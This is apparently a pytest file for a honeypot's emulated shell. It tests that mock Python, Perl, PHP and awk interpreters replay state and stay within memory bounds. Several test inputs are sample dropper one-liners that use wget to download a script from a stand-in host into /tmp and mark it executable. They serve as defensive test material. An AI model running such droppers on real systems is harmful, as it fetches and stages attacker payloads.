"""Programs in Python, Perl, PHP and awk are run again from the start each
time they need something of the host. Each run has to be told what the first
was, also where the program has changed the answer since."""

import time

import pytest

from honeypot.core import mini_perl, mini_php, mini_python, watchdog
from honeypot.core.identity import _derive
from honeypot.core.identity import _store as identity_store
from honeypot.core.session import session_manager
from honeypot.core.shell_state import shell_states
from honeypot.core.streams import plain
from honeypot.tests.test_shell_hardening import _deployment, run  # noqa: F401 - fixture


@pytest.fixture
def host(monkeypatch):
    """A shell on a host that has PHP, and the addresses that were fetched."""
    identity, fetched = _derive(2), []
    monkeypatch.setattr(identity_store, "get", lambda: identity)

    async def record(_sid, kind, details, *_a, **_k):
        if details.get("url"):
            fetched.append(details["url"])

    monkeypatch.setattr(session_manager, "record_network_event", record)
    yield fetched
    shell_states.drop("replay")


async def said(line):
    text, ended = await run("replay", line)
    return plain(text), ended["exit_status"]


URL = "http://203.0.113.9/x.sh"


class TestLookChangeRun:
    """Droppers look whether they have been there before they start."""

    @pytest.mark.parametrize("line", [
        f"""python3 -c 'import os
if not os.path.exists("/tmp/.lock"):
    open("/tmp/.lock", "w").write("1")
    os.system("wget -q {URL} -O /tmp/x.sh")
    os.chmod("/tmp/x.sh", 0o755)
    print("went on")'""",
        f"""python3 -c 'import os
if "d" not in os.listdir("/tmp"):
    os.mkdir("/tmp/d")
    os.system("wget -q {URL} -O /tmp/x.sh; chmod 755 /tmp/x.sh")
    print("went on")'""",
        f"""perl -e 'if (! -e "/tmp/.lock") {{ open(F, ">/tmp/.lock"); print F "1"; close F; system("wget -q {URL} -O /tmp/x.sh");
chmod 0755, "/tmp/x.sh" or die "no: $!"; print "went on\\n"; }}'""",
        f"""php -r 'if (!file_exists("/tmp/.lock")) {{ file_put_contents("/tmp/.lock", "1"); system("wget -q {URL} -O /tmp/x.sh");
chmod("/tmp/x.sh", 0755) or die("no"); echo "went on\\n"; }}'""",
        f"""php -r 'if (!in_array("d", scandir("/tmp"))) {{ mkdir("/tmp/d"); shell_exec("wget -q {URL} -O /tmp/x.sh; chmod 755 /tmp/x.sh"); echo "went on\\n"; }}'""",
        f"""awk 'BEGIN {{ if ((getline x < "/tmp/.lock") < 0) {{ system("echo 1 > /tmp/.lock"); system("wget -q {URL} -O /tmp/x.sh");
system("chmod 755 /tmp/x.sh"); print "went on" }} }}'""",
    ], ids=["python", "python-listdir", "perl", "php", "php-scandir", "awk"])
    async def test_the_branch_that_was_taken_is_followed_to_its_end(self, line, host):
        assert await said(line) == ("went on\n", 0)
        assert host == [URL]
        assert (await said("stat -c %a /tmp/x.sh"))[0] == "755\n"
        # And the second time everything is there.
        assert (await said(line))[0] == ""
        assert host == [URL]

    async def test_awk_reads_its_input_as_it_was(self, host):
        assert await said("printf 'a\\nb\\n' > /tmp/in; awk '{ system(\"echo x >> /tmp/in\"); print }' /tmp/in; wc -l < /tmp/in") == ("a\nb\n4\n", 0)

    async def test_two_downloads_are_two(self, host):
        out, _status = await said("""php -r 'file_put_contents("/tmp/a", file_get_contents("http://203.0.113.9/a.txt"));
file_put_contents("/tmp/b", file_get_contents("http://203.0.113.9/b.txt"));'; cmp -s /tmp/a /tmp/b; echo $?; ls -A /tmp | grep fetched; stat -c %s /tmp/a""")
        differ, size = out.split()
        assert differ == "1" and int(size) > 0
        assert host == ["http://203.0.113.9/a.txt", "http://203.0.113.9/b.txt"]


class TestBounds:
    HOST = dict(user="root", uid=0, home="/root", cwd="/root", pid=9, environment={}, hostname="h", release="5", version="v", cores=1,
                listdir=lambda path: ["a"], write=lambda *a: "", program=lambda name: True)

    def host(self, read=lambda path: b"x"):
        return mini_python.Host(read=read, kind=lambda path: "file", **self.HOST)

    def test_what_was_read_is_kept_once(self):
        journal: list = []
        program = mini_python.Python(self.host(lambda path: b"y" * 1000), journal)
        program.run("for i in range(500):\n    open('/a').read()\n")
        assert len(journal) == 500 and len({id(item) for item in journal}) == 1

    def test_reading_without_end_ends(self):
        for program in (mini_python.Python(self.host(), []), mini_php.Php(self.host(), [])):
            code = "import os\nwhile 1: os.path.exists('/a')" if isinstance(program, mini_python.Python) else "while (1) file_exists('/a');"
            program.run(code)
            assert program.endless and program.looked <= program.MAX_LOOKS + 1

    @pytest.mark.parametrize("make, code", [
        (mini_perl.Perl, '$b = "a" x 1000000; for ($i = 0; $i < 100000; $i++) { $a[$i] = $b . $i; }'),
        (mini_php.Php, '$b = str_repeat("a", 200000); for ($i = 0; $i < 100000; $i++) { $a[$i % 5000] = $b . $i; }'),
        (mini_python.Python, 'a = []\nb = "a" * 100000\nfor i in range(100000):\n    a.append(b + str(i))\n'),
    ], ids=["perl", "php", "python"])
    def test_memory_is_bounded(self, make, code):
        program, before, most = make(self.host(), []), watchdog.resident(), 0
        started = time.perf_counter()
        try:
            with watchdog.deadline(1.0):
                program.run(code) if make is not mini_perl.Perl else program.run(code, {})
        except (watchdog.Overrun, mini_python.Unknown):
            pass
        most = watchdog.resident() - before
        assert most < watchdog.MAX_GROWTH + 48 * 1024 * 1024
        assert time.perf_counter() - started < 2

    async def test_programs_within_programs_do_not_add_up(self, host):
        """Each starts the next while it holds as much as it may."""
        line = "true"
        for _ in range(3):
            line = "perl -e " + _quoted(f'$b = "a" x 900000; for (1..40) {{ $a[$_] = $b . $_; }} system({_perl(line)});')
        before = watchdog.resident()
        await said(line)
        assert watchdog.resident() - before < 100 * 1024 * 1024


    async def test_one_after_the_other_they_leave_nothing(self, host):
        hog = """perl -e '$b = "a" x 1000000; for ($i = 0; $i < 100000; $i++) { $a[$i] = $b . $i; }'"""
        await said("true")
        before = watchdog.resident()
        for _ in range(4):
            await said(hog)
        assert watchdog.resident() - before < 48 * 1024 * 1024


def _quoted(text):
    return "'" + text.replace("'", "'\\''") + "'"


def _perl(text):
    return '"' + "".join("\\" + c if c in '"\\$@' else c for c in text) + '"'
